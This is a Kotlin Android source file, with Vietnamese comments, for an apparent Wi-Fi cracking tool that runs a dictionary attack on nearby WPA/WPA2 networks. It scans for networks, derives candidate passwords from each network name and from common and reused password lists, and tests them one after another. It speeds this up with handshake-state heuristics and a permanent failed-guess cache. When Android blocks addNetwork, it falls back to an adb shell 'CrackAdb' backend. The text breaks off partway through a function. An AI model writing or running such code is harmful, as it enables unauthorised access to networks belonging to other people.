package com.wifimaster.wifi_master

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.net.wifi.SupplicantState
import android.net.wifi.WifiConfiguration
import android.net.wifi.WifiManager
import android.os.SystemClock
import android.util.Log
import com.wifimaster.wifi_master.dev.CrackAdb
import java.text.Normalizer
import java.util.concurrent.atomic.AtomicBoolean

/**
 * Dò mật khẩu cho các Wi-Fi WPA/WPA2 đang thấy nhưng chưa có mật khẩu trong app.
 * Với mỗi mạng, thử: (1) mật khẩu suy ra từ chính tên mạng theo luật, rồi (2) sổ mật khẩu mẫu và các mật khẩu thông dụng.
 * Dùng API cũ WifiManager.addNetwork (app đặt targetSdk=28) để không phải bấm xác nhận từng mạng.
 * Một số máy Android 13+ (Samsung, Xiaomi) chặn addNetwork — khi đó trả về UNSUPPORTED.
 *
 * Tăng tốc: nghe broadcast báo sai mật khẩu để bỏ cuộc ngay (không chờ hết giờ); thử mạng mạnh trước.
 */
object PasswordTester {
    private const val TAG = "wifiMaster"
    private const val TIMEOUT_MS = 10_000L

    // Bộ nhớ tăng tốc: một cặp (mạng, mật khẩu) đã thử SAI sẽ được GHI NHỚ LÂU DÀI và bỏ qua ở mọi
    // lần quét sau — mật khẩu Wi-Fi hiếm khi đổi nên không cần thử lại, tiết kiệm thời gian. Chỉ ghi
    // khi bắt tay xác thực CHẮC CHẮN sai (không ghi khi rớt sóng/hết giờ), nên né vĩnh viễn là an toàn.
    // Giữ tối đa MAX_FAILED mục mới nhất để không phình bộ nhớ.
    private const val MAX_FAILED = 20000
    // Mật khẩu đúng hoàn tất bắt tay 4 bước trong ~1-2s. Vào bắt tay mà quá mốc này chưa COMPLETED
    // thì coi là sai → thoát sớm (thay vì chờ hết TIMEOUT_MS) để quét nhanh hơn nhiều. 2.5s vẫn rộng
    // hơn hẳn thời gian bắt tay của mật khẩu đúng (~1-2s), nhưng cắt một nửa thời gian mỗi lần thử sai
    // trên router giữ supplicant KẸT trong FOUR_WAY_HANDSHAKE (không rớt ra, không phát lỗi xác thực).
    private const val HANDSHAKE_GRACE_MS = 2_500L
    // Sai mật khẩu thì supplicant QUAY LẠI bắt tay 4 bước nhiều lần trước khi bỏ. Vào lại quá số lần
    // này → kết luận sai ngay, không phải chờ hết HANDSHAKE_GRACE_MS (nhanh hơn trên máy không phát
    // broadcast lỗi xác thực). Lần vào đầu tiên tính là 1, nên >2 nghĩa là đã thử khoá hỏng ~2 lần.
    private const val MAX_HANDSHAKE = 2

    // Quét gom dần: kích hoạt một lần quét rồi đọc lại scanResults nhiều lần trong một cửa sổ ngắn,
    // gộp theo SSID. AP yếu / hiện chậm nhờ vậy không bị sót như khi chỉ chụp một lần. Dừng sớm khi
    // số mạng đã ổn định qua vài vòng (sau SCAN_MIN_MS) để không kéo dài cửa sổ khi đã đủ.
    private const val SCAN_WINDOW_MS = 2_500L
    private const val SCAN_MIN_MS = 600L
    private const val SCAN_POLL_MS = 300L

    enum class Status { MATCHED, WRONG, UNSUPPORTED, SKIPPED, ERROR }

    // Kết quả thử một mật khẩu. WRONG_CONFIRMED: chắc chắn sai (bắt tay 4 bước thất bại) → cache lại.
    // WRONG_INCONCLUSIVE: không kết luận được (hết giờ, tín hiệu yếu…) → KHÔNG cache để khỏi bỏ nhầm.
    private enum class Attempt { MATCHED, WRONG_CONFIRMED, WRONG_INCONCLUSIVE, UNSUPPORTED }
    private enum class Probe { MATCHED, WRONG, TIMEOUT }
    data class Result(val ssid: String, val password: String, val status: Status, val message: String? = null)

    @Volatile private var running = false
    private val cancelled = AtomicBoolean(false)
    // Điều khiển người dùng trong lúc quét: tạm dừng, sang mạng kế, lùi mạng trước.
    @Volatile private var paused = false
    private val skip = AtomicBoolean(false)
    private val back = AtomicBoolean(false)
    private val dbg = StringBuilder() // nhật ký chẩn đoán, ghi ra file getExternalFilesDir/pt_debug.txt

    fun cancel() { cancelled.set(true); paused = false }
    fun pause() { paused = true }
    fun resume() { paused = false }
    fun skipNetwork() { skip.set(true); paused = false }     // Mạng kế
    fun previousNetwork() { back.set(true); paused = false } // Mạng trước

    /** Chờ trong lúc tạm dừng; trả false nếu bị huỷ (để thoát hẳn). */
    private fun waitWhilePaused(): Boolean {
        while (paused && !cancelled.get() && !skip.get() && !back.get()) Thread.sleep(200)
        return !cancelled.get()
    }

    /**
     * Chạy test trên luồng nền. [targets] là danh sách SSID cần quét (null/rỗng = mọi mạng WPA đang
     * thấy chưa có mật khẩu). [onProgress] báo tiến độ, [onDone] gọi đúng một lần với kết quả cuối.
     */
    fun run(
        ctx: Context,
        targets: List<String>? = null,
        onProgress: (done: Int, total: Int, current: String, password: String, pwDone: Int, pwTotal: Int) -> Unit,
        onFound: (ssid: String, password: String) -> Unit,
        onDone: (List<Result>) -> Unit,
    ) = WifiMonitor.io.execute {
        if (running) { onDone(listOf(Result("", "", Status.ERROR, "busy"))); return@execute }
        running = true
        cancelled.set(false)
        paused = false
        skip.set(false)
        back.set(false)
        val onlyTargets = targets?.filter { it.isNotEmpty() }?.toHashSet()?.takeIf { it.isNotEmpty() }
        dbg.setLength(0)
        dbg.appendLine("=== PasswordTester run @${System.currentTimeMillis()} ===")
        val results = LinkedHashMap<String, Result>() // theo SSID: revisit (lùi mạng) ghi đè, không nhân đôi

        // Nghe lỗi xác thực để bỏ cuộc ngay khi mật khẩu sai, thay vì chờ hết TIMEOUT.
        val authError = AtomicBoolean(false)
        @Suppress("DEPRECATION")
        val receiver = object : BroadcastReceiver() {
            override fun onReceive(c: Context?, intent: Intent?) {
                if (intent?.action == WifiManager.SUPPLICANT_STATE_CHANGED_ACTION &&
                    intent.getIntExtra(WifiManager.EXTRA_SUPPLICANT_ERROR, -1) == WifiManager.ERROR_AUTHENTICATING
                ) {
                    authError.set(true)
                }
            }
        }
        var registered = false
        // Mạng chính đang dùng trước khi dò. Máy này không giữ được Wi-Fi chính trong lúc thử
        // (mỗi lần thử chiếm sóng → rớt mạng), nên sau khi dò xong ta ép nối lại đúng mạng này.
        var priorNetId = -1
        try {
            runCatching {
                ctx.registerReceiver(receiver, IntentFilter(WifiManager.SUPPLICANT_STATE_CHANGED_ACTION))
                registered = true
            }

            val wm = ctx.getSystemService(WifiManager::class.java)
            val store = WifiStore.get(ctx)
            @Suppress("DEPRECATION")
            runCatching { priorNetId = wm.connectionInfo?.networkId ?: -1 }
            dbg.appendLine("priorNetId=$priorNetId")

            // 1) Các mạng đang thấy. Quét gom dần (A): bật một lần quét rồi đọc lại scanResults nhiều
            //    lần trong cửa sổ ngắn, gộp theo SSID (giữ tín hiệu mạnh nhất). Chỉ giữ mạng WPA/WPA2
            //    (PSK). Dừng sớm khi số mạng ổn định qua 2 vòng (sau SCAN_MIN_MS) để khỏi kéo dài.
            @Suppress("DEPRECATION")
            runCatching { wm.startScan() }
            val levelBySsid = HashMap<String, Int>()
            val scanStart = SystemClock.elapsedRealtime()
            var stablePolls = 0
            var prevCount = -1
            do {
                @Suppress("DEPRECATION")
                for (r in wm.scanResults ?: emptyList()) {
                    val s = WifiMonitor.cleanSsid(r.SSID) ?: continue
                    if ((r.capabilities ?: "").contains("PSK")) {
                        val lv = r.level
                        if (lv > (levelBySsid[s] ?: Int.MIN_VALUE)) levelBySsid[s] = lv
                    }
                }
                val n = levelBySsid.size
                stablePolls = if (n == prevCount) stablePolls + 1 else 0
                prevCount = n
                val elapsed = SystemClock.elapsedRealtime() - scanStart
                if (n > 0 && elapsed >= SCAN_MIN_MS && stablePolls >= 2) break
                if (cancelled.get()) break
                Thread.sleep(SCAN_POLL_MS)
            } while (SystemClock.elapsedRealtime() - scanStart < SCAN_WINDOW_MS)
            dbg.appendLine("scan window: ${SystemClock.elapsedRealtime() - scanStart}ms psk=${levelBySsid.size}")
            if (levelBySsid.isEmpty()) { onDone(listOf(Result("", "", Status.ERROR, "no_scan"))); return@execute }

            // 2) Dò MỌI mạng WPA/WPA2 đang thấy mà app chưa có mật khẩu — kể cả mạng ở nhóm
            //    "Có thể truy cập" (đã lưu trên máy nhưng app chưa có mật khẩu) VÀ cả mạng đang nối
            //    (để xác nhận mật khẩu trong sổ và lưu vào Lịch sử). Không lọc theo tín hiệu.
            //    Sắp mạng mạnh trước để có kết quả sớm.
            val book = store.passwordBook()
            val saved = book.mapTo(HashSet()) { it.first }
            // Chỉ mục "cùng router khác băng tần": khoá chuẩn hoá (bỏ 2.4G/5G/…) -> mật khẩu đã lưu.
            // Dùng làm ứng viên ĐẦU TIÊN cho một mạng đích trùng khoá (khả năng trúng rất cao).
            val byBand = HashMap<String, LinkedHashSet<String>>()
            for ((s, pw) in book) {
                if (pw.isEmpty()) continue
                val k = bandKey(s)
                if (k.isNotEmpty()) byBand.getOrPut(k) { LinkedHashSet() }.add(pw)
            }
            val prefs = Prefs.of(ctx)
            // Mật khẩu mẫu để thử: mật khẩu HAY DÙNG trong Lịch sử (đặt cho >=2 mạng), rồi sổ
            // người dùng tự thêm, rồi mật khẩu thông dụng. Gộp qua LinkedHashSet để bỏ trùng.
            // Ưu tiên: mật khẩu được dùng cho NHIỀU mạng (theo Lịch sử) thử trước cho nhanh ra kết quả;
            // sortedByDescending ổn định nên các mật khẩu cùng số lần giữ nguyên thứ tự gốc.
            val counts = store.passwordCounts()
            val frequent = counts.filterValues { it >= 2 }.keys
            val loose = LinkedHashSet<String>().apply {
                addAll(frequent)
                addAll(store.passwordList(prefs))
                addAll(store.commonList(prefs))
            }.toList().sortedByDescending { counts[it] ?: 0 }
            // Bộ nhớ mật khẩu-thất-bại, NHÓM THEO SSID: bỏ qua các mật khẩu đã thử sai cho đúng mạng đó.
            // Nhóm theo mạng để có thể xoá cache riêng từng Wi-Fi.
            val failed = loadFailed(prefs)
            // Chỉ quét các mạng người dùng chọn (nếu có); mặc định là mọi mạng WPA chưa có mật khẩu.
            val targetList = levelBySsid.keys
                .filter { it !in saved && (onlyTargets == null || it in onlyTargets) }
                .sortedByDescending { levelBySsid[it] ?: Int.MIN_VALUE }
            // Log chẩn đoán (chỉ tên mạng, không log mật khẩu): vì sao một mạng được/không được dò.
            dbg.appendLine("psk=${levelBySsid.size} savedPw=${saved.size} current='${WifiMonitor.current}' looseCount=${loose.size} targets=${targetList.size}")
            dbg.appendLine("savedSsids=$saved")
            for (s in levelBySsid.keys) {
                dbg.appendLine("net='$s' lvl=${levelBySsid[s]} ${if (s in saved) "skip:hasPassword" else "TEST"}")
            }
            Log.i(TAG, "PT targets=${targetList.size} current=${WifiMonitor.current}")
            if (targetList.isEmpty()) { onDone(listOf(Result("", "", Status.SKIPPED, "no_candidate"))); return@execute }

            // 3) Dựng trước DANH SÁCH mật khẩu sẽ thử cho từng mạng (suy từ tên + mật khẩu trong sổ,
            //    bỏ các cặp đã thử-sai gần đây). Việc này không đụng tới sóng nên làm trước được, nhờ đó
            //    biết TỔNG số mật khẩu để hiện "đã thử X/Y" cho người dùng theo dõi còn bao nhiêu.
            val plan = LinkedHashMap<String, List<String>>()
            var skippedPw = 0 // số mật khẩu bị NÉ nhờ nhớ đã-thử-sai trước đó (chỉ ghi log chẩn đoán)
            var bandHints = 0 // số mạng có gợi ý mật khẩu theo băng tần (chỉ ghi log chẩn đoán)
            for (ssid in targetList) {
                // Thứ tự thử: mật khẩu có SỐ LẦN THÀNH CÔNG (số mạng đã dùng) cao nhất trước, rồi
                // giảm dần. sortedByDescending ổn định nên trong nhóm cùng số (kể cả các mật khẩu
                // suy từ tên mạng, vốn có số lần = 0) vẫn giữ thứ tự gốc: tên mạng trước, mẫu sau.
                // Mật khẩu của mạng đã lưu CÙNG TÊN khác băng tần: thử TRƯỚC mọi thứ (tỉ lệ trúng cao),
                // không để số-lần-thành-công kéo nó xuống dưới. Phần còn lại giữ cách sắp cũ.
                val bandPws = byBand[bandKey(ssid)]?.toList() ?: emptyList()
                if (bandPws.isNotEmpty()) bandHints++
                val rest = LinkedHashSet<String>().apply { addAll(namePasswords(ssid)); addAll(loose) }
                    .filter { it !in bandPws }
                    .sortedByDescending { counts[it] ?: 0 }
                val allPws = bandPws + rest
                val seen = failed[ssid]
                val pws = if (seen == null) allPws else allPws.filter { pwKey(ssid, it) !in seen }
                skippedPw += allPws.size - pws.size
                plan[ssid] = pws
            }
            val totalPw = plan.values.sumOf { it.size }
            var triedPw = 0
            dbg.appendLine("plan: totalPw=$totalPw skippedByCache=$skippedPw failedCache=${failed.size} bandHints=$bandHints")

            // 4) Thử từng mạng; với mỗi mạng thử lần lượt mật khẩu đã dựng ở trên.
            //    Dùng chỉ số (while) để người dùng Tạm dừng / sang Mạng kế / lùi Mạng trước được.
            //    Kết quả lưu theo SSID (revisit thì ghi đè) để không nhân đôi khi lùi lại.
            var savedAny = false
            // (F) Khi addNetwork bị máy chặn (UNSUPPORTED) ta chuyển sang backend adb nội bộ dùng
            //     `cmd wifi connect-network`. Bật một lần rồi giữ cho mọi mạng còn lại của phiên.
            var shellMode = false
            var i = 0
            while (i < targetList.size) {
                if (cancelled.get()) break
                skip.set(false); back.set(false)
                val ssid = targetList[i]
                val pws = plan[ssid] ?: emptyList()
                // pwDone/pwTotal là vị trí mật khẩu TRONG MẠNG hiện tại (0/N khi mới vào mạng).
                onProgress(i, targetList.size, ssid, "", 0, pws.size)
                if (!waitWhilePaused()) break // bị huỷ trong lúc tạm dừng
                if (pws.isEmpty()) {
                    // Mọi mật khẩu đều đã thử-sai trong ngày → bỏ qua, không đụng tới sóng (nhanh).
                    dbg.appendLine("--- skip '$ssid': mật khẩu đã thử-sai gần đây ---")
                    results[ssid] = Result(ssid, "", Status.WRONG)
                    i++
                    continue
                }
                dbg.appendLine("--- try '$ssid' candidates=${pws.size} ---")
                var outcome = Status.WRONG
                var hitPw = ""
                var tried = 0
                for (pw in pws) {
                    if (cancelled.get() || skip.get() || back.get()) break
                    if (!waitWhilePaused()) break
                    if (cancelled.get() || skip.get() || back.get()) break
                    tried++
                    triedPw++
                    onProgress(i, targetList.size, ssid, pw, tried, pws.size)
                    var a = if (shellMode) tryOneShell(ctx, wm, ssid, pw, authError)
                            else tryOne(wm, ssid, pw, authError)
                    // addNetwork bị chặn và chưa bật backend adb → thử bật rồi dò lại cùng mật khẩu bằng
                    // shell. Bật được thì giữ shellMode cho các mật khẩu/mạng sau; không được thì báo
                    // UNSUPPORTED như cũ (hướng dẫn người dùng nối thủ công).
                    if (a == Attempt.UNSUPPORTED && !shellMode && CrackAdb.begin(ctx)) {
                        shellMode = true
                        dbg.appendLine("--- switch to adb shell backend ---")
                        a = tryOneShell(ctx, wm, ssid, pw, authError)
                    }
                    if (a == Attempt.MATCHED) { outcome = Status.MATCHED; hitPw = pw; onFound(ssid, pw); break }
                    if (a == Attempt.UNSUPPORTED) { outcome = Status.UNSUPPORTED; break }
                    // Chỉ đánh dấu thất bại khi CHẮC CHẮN sai (bắt tay thất bại), không phải do tín hiệu
                    // yếu/hết giờ — tránh bỏ nhầm một mật khẩu đúng ở lần quét sau.
                    if (a == Attempt.WRONG_CONFIRMED)
                        failed.getOrPut(ssid) { HashMap() }[pwKey(ssid, pw)] = System.currentTimeMillis()
                }
                dbg.appendLine("=> '$ssid' $outcome after $tried try (skip=${skip.get()} back=${back.get()})")
                // Lùi mạng trước: không ghi kết quả cho mạng đang bỏ dở, nhảy về mạng trước.
                if (back.get() && !cancelled.get()) { i = maxOf(0, i - 1); continue }
                results[ssid] = Result(ssid, hitPw, outcome)
                if (outcome == Status.MATCHED) {
                    // Lưu mật khẩu đúng vào sổ để tab Lịch sử cập nhật ngay.
                    runCatching { store.setPassword(ssid, hitPw) }.onSuccess { savedAny = true }
                }
                i++
            }
            onProgress(targetList.size, targetList.size, "", "", 0, 0)
            if (savedAny) WifiStore.notifyChange()
            runCatching { saveFailed(prefs, failed) } // ghi nhớ các lần sai để lần sau quét nhanh hơn
            onDone(results.values.toList())
        } catch (e: Exception) {
            Log.e(TAG, "testPasswords: ${e.javaClass.simpleName}", e)
            onDone(results.values.toList() + Result("", "", Status.ERROR, e.message))
        } finally {
            // (F) Đóng backend adb nếu đã dùng: ngắt adb, trả Wireless debugging về như cũ.
            runCatching { CrackAdb.end(ctx) }
            // Khôi phục Wi-Fi chính: ép quay lại ĐÚNG mạng đang dùng trước khi dò, cho nhanh và
            // không kẹt ở mạng lạ; rồi bật lại mọi mạng để autojoin về sau vẫn bình thường.
            runCatching {
                val wm = ctx.getSystemService(WifiManager::class.java)
                @Suppress("DEPRECATION")
                wm?.let { m ->
                    if (priorNetId >= 0) {
                        m.enableNetwork(priorNetId, true) // true = ưu tiên chọn lại mạng chính
                        m.reconnect()
                        // Chờ ngắn tới khi về đúng mạng (tối đa 6s) để người dùng có mạng ngay.
                        val dl = SystemClock.elapsedRealtime() + 6_000
                        while (SystemClock.elapsedRealtime() < dl && m.connectionInfo?.networkId != priorNetId) Thread.sleep(300)
                    }
                    m.configuredNetworks?.forEach { m.enableNetwork(it.networkId, false) }
                    m.reconnect()
                }
            }
            if (registered) runCatching { ctx.unregisterReceiver(receiver) }
            // Ghi nhật ký chẩn đoán ra file để đọc lại sau (sống sót khi adb rớt).
            runCatching { java.io.File(ctx.getExternalFilesDir(null), "pt_debug.txt").writeText(dbg.toString()) }
            running = false
        }
    }

    /**
     * Mật khẩu suy ra từ tên Wi-Fi (viết liền, bỏ dấu) theo luật người dùng đặt:
     *  1) viết thường toàn bộ;
     *  2) viết hoa chữ cái đầu, còn lại viết thường;
     *  3) viết hoa chữ cái đầu mỗi từ.
     *  4) Nếu chưa đủ 8 ký tự thì chèn số đếm 1,2,3… cho đủ 8 (vd: test -> test1234).
     * Chỉ giữ chuỗi dài 8..63 (ràng buộc mật khẩu WPA). internal để test gọi được.
     */
    /** Khoá cache cho cặp (mạng, mật khẩu) — hash ngắn, KHÔNG lưu mật khẩu dạng thô. */
    private fun pwKey(ssid: String, pw: String): String =
        java.security.MessageDigest.getInstance("SHA-256").digest("$ssid\u0000$pw".toByteArray())
            .take(9).joinToString("") { "%02x".format(it) }

    /**
     * Nạp bộ nhớ mật khẩu-thất-bại, NHÓM THEO SSID: `{ ssid: { pwKey: ts } }` (giữ lâu dài, không hết hạn).
     * Tự bỏ qua dữ liệu định dạng cũ (phẳng) — chỉ là cache tốc độ, mất thì quét lại một lần.
     */
    private fun loadFailed(prefs: android.content.SharedPreferences): MutableMap<String, MutableMap<String, Long>> {
        val raw = prefs.getString("failedPw", null) ?: return HashMap()
        return runCatching {
            val root = org.json.JSONObject(raw)
            HashMap<String, MutableMap<String, Long>>().apply {
                for (ssid in root.keys()) {
                    val inner = root.optJSONObject(ssid) ?: continue // bỏ mục định dạng cũ
                    val bucket = HashMap<String, Long>()
                    for (k in inner.keys()) bucket[k] = inner.optLong(k)
                    if (bucket.isNotEmpty()) put(ssid, bucket)
                }
            }
        }.getOrDefault(HashMap())
    }

    /** Lưu bộ nhớ mật khẩu-thất-bại (giữ tối đa [MAX_FAILED] mục mới nhất trên toàn bộ cho gọn). */
    private fun saveFailed(prefs: android.content.SharedPreferences, m: Map<String, MutableMap<String, Long>>) {
        val total = m.values.sumOf { it.size }
        var keep = m
        if (total > MAX_FAILED) {
            // Giữ MAX_FAILED cặp có thời gian mới nhất trên toàn bộ các mạng.
            val cutoff = m.values.flatMap { it.values }.sortedDescending().take(MAX_FAILED).lastOrNull() ?: 0L
            keep = m.mapValues { (_, b) -> b.filterValues { it >= cutoff }.toMutableMap() }.filterValues { it.isNotEmpty() }
        }
        val root = org.json.JSONObject()
        for ((ssid, bucket) in keep) {
            val inner = org.json.JSONObject()
            for ((k, v) in bucket) inner.put(k, v)
            root.put(ssid, inner)
        }
        prefs.edit().putString("failedPw", root.toString()).apply()
    }

    /** Xoá nhớ mật khẩu-thất-bại của MỘT mạng. Trả về số mật khẩu đã quên (để báo cho người dùng). */
    fun clearFailed(ctx: Context, ssid: String): Int {
        val prefs = Prefs.of(ctx)
        val failed = loadFailed(prefs)
        val n = failed.remove(ssid)?.size ?: 0
        if (n > 0) saveFailed(prefs, failed)
        return n
    }

    /** Xoá toàn bộ nhớ mật khẩu-thất-bại của mọi mạng. */
    fun clearAllFailed(ctx: Context) {
        Prefs.of(ctx).edit().remove("failedPw").apply()
    }

    internal fun namePasswords(ssid: String): List<String> {
        val words = ssid.trim().split(Regex("\\s+"))
            .map { w -> stripDiacritics(w).filter { it.isLetterOrDigit() } }
            .filter { it.isNotEmpty() }
        if (words.isEmpty()) return emptyList()
        val base = words.joinToString("")
        val lower = base.lowercase()
        val capFirst = lower.replaceFirstChar { it.uppercaseChar() }
        val title = words.joinToString("") { w -> w.lowercase().replaceFirstChar { it.uppercaseChar() } }
        return listOf(lower, capFirst, title).map { pad8(it) }.filter { it.length in 8..63 }.distinct()
    }

    /** Chèn số đếm 1,2,3… vào cuối cho đủ 8 ký tự; chuỗi đã đủ dài thì giữ nguyên. */
    private fun pad8(s: String): String {
        if (s.length >= 8) return s
        val sb = StringBuilder(s)
        var n = 1
        while (sb.length < 8) { sb.append(n % 10); n++ }
        return sb.toString()
    }

    /** Bỏ dấu tiếng Việt (kể cả đ/Đ) để tạo tên "viết liền không dấu". */
    private fun stripDiacritics(s: String): String =
        Normalizer.normalize(s, Normalizer.Form.NFD)
            .replace(Regex("\\p{M}+"), "")
            .replace('đ', 'd').replace('Đ', 'D')

    /**
     * Khoá so khớp "cùng router, khác băng tần": bỏ token băng tần (2.4G/5G/5GHz/6G…) và mọi
     * dấu phân cách, để hai tên chỉ khác băng tần đưa về cùng một khoá. "Nhà 5GHz", "Nha_5G",
     * "Nhà (2.4G)" → "nha". Số đi liền trong tên thật được giữ: "Shop5" → "shop5" (không có 'g',
     * không có dấu phân cách đứng trước). Token không kèm 'g' chỉ bị cắt khi nằm ở CUỐI tên
     * ("Home_5", "Home-2.4"), nên "Office 5 sao" không bị đụng tới. Dùng để lấy mật khẩu của một
     * mạng đã lưu cùng tên khác băng tần làm ứng viên đầu tiên (khả năng trúng rất cao). Rỗng nếu
     * tên chỉ gồm token băng tần/dấu.
     */
    internal fun bandKey(ssid: String): String {
        var s = stripDiacritics(ssid).lowercase()
        // 1) Số băng tần kèm 'g'/'ghz' ở bất kỳ đâu: "5g", "2.4ghz", "home5 g", "24g", "5.8g".
        //    Dùng lookbehind/lookahead thay \b vì '_' là ký tự "word" nên \b không nhận ranh giới ở "nha_5g".
        //    (?<![0-9]): số băng tần không được nối sau một chữ số khác ("home125g" giữ nguyên).
        //    (?![0-9a-z]): sau 'g'/'hz' không được là chữ-số ("5gstore", "5ghome" giữ nguyên).
        s = s.replace(Regex("[\\s_()\\[\\].-]*(?<![0-9])(2\\.?4|5\\.?8|5|6|2|24|60)\\s*g(?:hz)?(?![0-9a-z])"), "")
        // 2) Số băng tần KHÔNG kèm 'g' nhưng ở CUỐI sau dấu phân cách: "home_5", "home-2.4", "home (5)".
        s = s.replace(Regex("[\\s_()\\[\\].-]+(2\\.?4|5|6)[\\s)\\]._-]*$"), "")
        // 3) Bỏ các dấu phân cách / ký tự không phải chữ-số còn lại.
        return s.filter { it.isLetterOrDigit() }
    }

    /**
     * Thử một cặp (ssid, password) bằng cách bật đúng cấu hình đó rồi chờ máy nối ĐÚNG mạng ấy.
     * MATCHED: supplicant hoàn tất và đang ở đúng SSID/netId vừa bật → mật khẩu đúng.
     * WRONG: lỗi xác thực hoặc hết thời gian chờ mà không vào được đúng mạng → mật khẩu sai
     *        (máy có thể tự nối lại mạng khác đã lưu; không tính là khớp).
     * UNSUPPORTED: addNetwork bị từ chối (máy chặn) hoặc Wi-Fi đang tắt → hướng dẫn kết nối thủ công.
     */
    @Suppress("DEPRECATION")
    private fun tryOne(wm: WifiManager, ssid: String, password: String, authError: AtomicBoolean): Attempt {
        if (!wm.isWifiEnabled) return Attempt.UNSUPPORTED
        val cfg = WifiConfiguration().apply {
            SSID = "\"$ssid\""
            preSharedKey = "\"$password\""
            allowedKeyManagement.set(WifiConfiguration.KeyMgmt.WPA_PSK)
            allowedGroupCiphers.set(WifiConfiguration.GroupCipher.CCMP)
            allowedGroupCiphers.set(WifiConfiguration.GroupCipher.TKIP)
            allowedPairwiseCiphers.set(WifiConfiguration.PairwiseCipher.CCMP)
            allowedPairwiseCiphers.set(WifiConfiguration.PairwiseCipher.TKIP)
            allowedProtocols.set(WifiConfiguration.Protocol.RSN)
            allowedProtocols.set(WifiConfiguration.Protocol.WPA)
        }
        // Dọn cấu hình cũ của chính app cho SSID này để tránh bản trùng / nhầm netId khi xác nhận.
        runCatching {
            wm.configuredNetworks?.filter { it.SSID == "\"$ssid\"" }?.forEach { wm.removeNetwork(it.networkId) }
        }
        val netId = try {
            wm.addNetwork(cfg)
        } catch (e: Exception) {
            Log.w(TAG, "addNetwork denied: ${e.javaClass.simpleName}")
            return Attempt.UNSUPPORTED
        }
        if (netId < 0) { dbg.appendLine("  '$ssid' pwLen=${password.length} addNetwork=$netId"); return Attempt.UNSUPPORTED }

        val probe = try {
            wm.disconnect()
            if (!wm.enableNetwork(netId, true)) { wm.removeNetwork(netId); dbg.appendLine("  '$ssid' enableNetwork=false"); return Attempt.UNSUPPORTED }
            authError.set(false) // bỏ lỗi cũ trước khi thử mạng này
            wm.reconnect()
            awaitConnected(wm, ssid, netId, authError)
        } catch (e: Exception) {
            Log.w(TAG, "tryOne: ${e.javaClass.simpleName}")
            Probe.TIMEOUT
        }
        dbg.appendLine("  '$ssid' pwLen=${password.length} netId=$netId probe=$probe authErr=${authError.get()}")

        // Luôn dọn cấu hình tạm, kể cả khi khớp: không để lại side effect.
        runCatching { wm.removeNetwork(netId) }
        return when (probe) {
            Probe.MATCHED -> Attempt.MATCHED
            Probe.WRONG -> Attempt.WRONG_CONFIRMED
            Probe.TIMEOUT -> Attempt.WRONG_INCONCLUSIVE
        }
    }

    /**
     * (F) Thử một cặp (ssid, pw) qua backend adb nội bộ: lệnh `cmd wifi connect-network` (quyền shell)
     * thêm + bật mạng, rồi dùng chính [awaitConnected] quan sát qua WifiManager để kết luận đúng/sai —
     * y như chế độ addNetwork, kể cả thoát sớm theo số lần bắt tay (B). Mạng do shell thêm có netId
     * riêng nên khớp theo SSID. Gửi lệnh hỏng (adb rớt, nối lại không xong) → coi là không kết luận.
     */
    @Suppress("DEPRECATION")
    private fun tryOneShell(ctx: Context, wm: WifiManager, ssid: String, password: String, authError: AtomicBoolean): Attempt {
        if (!wm.isWifiEnabled) return Attempt.UNSUPPORTED
        authError.set(false)
        if (!CrackAdb.connect(ctx, ssid, password)) return Attempt.WRONG_INCONCLUSIVE
        val probe = awaitConnected(wm, ssid, -1, authError, matchSsidOnly = true)
        runCatching { CrackAdb.forget(ctx, ssid) } // dọn cấu hình tạm, không để tự nối lại / lẫn lần sau
        dbg.appendLine("  (shell) '$ssid' pwLen=${password.length} probe=$probe authErr=${authError.get()}")
        return when (probe) {
            Probe.MATCHED -> Attempt.MATCHED
            Probe.WRONG -> Attempt.WRONG_CONFIRMED
            Probe.TIMEOUT -> Attempt.WRONG_INCONCLUSIVE
        }
    }

    /**
     * Chờ supplicant hoàn tất ĐÚNG mạng vừa bật — không nhận nhầm khi máy nối lại mạng khác.
     * Thoát sớm khi bị huỷ hoặc khi có lỗi xác thực (sai mật khẩu).
     */
    @Suppress("DEPRECATION")
    private fun awaitConnected(
        wm: WifiManager, ssid: String, netId: Int, authError: AtomicBoolean, matchSsidOnly: Boolean = false,
    ): Probe {
        val deadline = SystemClock.elapsedRealtime() + TIMEOUT_MS
        var last = ""
        var handshakeStart = 0L // thời điểm lần đầu vào giai đoạn bắt tay (0 = chưa vào)
        var handshakeCount = 0 // (B) số lần VÀO LẠI bắt tay 4 bước; sai mật khẩu thường lặp nhiều lần
        var prevState: SupplicantState? = null
        while (SystemClock.elapsedRealtime() < deadline) {
            if (cancelled.get()) { dbg.appendLine("    await '$ssid' cancelled"); return Probe.TIMEOUT }
            if (authError.get()) { dbg.appendLine("    await '$ssid' authError last=[$last]"); return Probe.WRONG }
            val info = wm.connectionInfo
            val st = info?.supplicantState
            last = "nid=${info?.networkId} ssid='${info?.ssid?.trim('"')}' state=$st"
            // Chỉ tính khớp khi đang nối ĐÚNG cấu hình vừa bật (netId). Chỉ khi máy giấu
            // networkId (-1) mới xét tới tên mạng — tránh nhận nhầm cấu hình sẵn có của máy
            // cho cùng SSID (mạng đã lưu / mạng đang nối).
            // matchSsidOnly: mạng do shell thêm (backend adb) có netId riêng của shell nên chỉ khớp theo
            // tên + COMPLETED. Chế độ addNetwork thường vẫn so netId để không nhận nhầm cấu hình sẵn có.
            val okSsid = info?.ssid?.trim('"') == ssid
            if (info != null && st == SupplicantState.COMPLETED &&
                (if (matchSsidOnly) okSsid
                else (info.networkId == netId || (info.networkId == -1 && okSsid)))
            ) {
                return Probe.MATCHED
            }
            // Đã bắt đầu bắt tay 4 bước? Nếu sau HANDSHAKE_GRACE_MS vẫn chưa COMPLETED → sai mật khẩu.
            if (st == SupplicantState.ASSOCIATED || st == SupplicantState.FOUR_WAY_HANDSHAKE ||
                st == SupplicantState.GROUP_HANDSHAKE
            ) {
                if (handshakeStart == 0L) handshakeStart = SystemClock.elapsedRealtime()
            }
            // (B) Đếm mỗi lần VÀO LẠI bắt tay 4 bước. Quá MAX_HANDSHAKE → kết luận sai sớm, không chờ
            //     hết HANDSHAKE_GRACE_MS. Nhanh hơn trên máy không phát broadcast lỗi xác thực.
            if (st == SupplicantState.FOUR_WAY_HANDSHAKE && prevState != SupplicantState.FOUR_WAY_HANDSHAKE) {
                handshakeCount++
            }
            // (B2) Đã vào bắt tay rồi mà supplicant RỚT RA (ngắt / quét lại / ngủ) → bắt tay thất bại,
            //      sai mật khẩu. Thoát ngay thay vì chờ, cho router nào rớt-rồi-thử-lại thay vì kẹt.
